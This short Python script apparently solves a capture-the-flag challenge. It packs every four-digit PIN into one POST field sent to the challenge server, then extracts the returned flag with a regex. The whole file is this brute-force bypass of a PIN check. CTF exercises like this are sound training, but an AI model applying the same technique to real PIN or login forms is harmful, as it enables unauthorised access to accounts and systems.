#!/usr/bin/env python3
import requests, re

payload = ''.join(f'{i:04}' for i in range(10000))

r = requests.post('http://pincode.challs.olicyber.it', data={'pincode': payload})
print(re.search(r'flag\{.*?\}', r.text).group(0))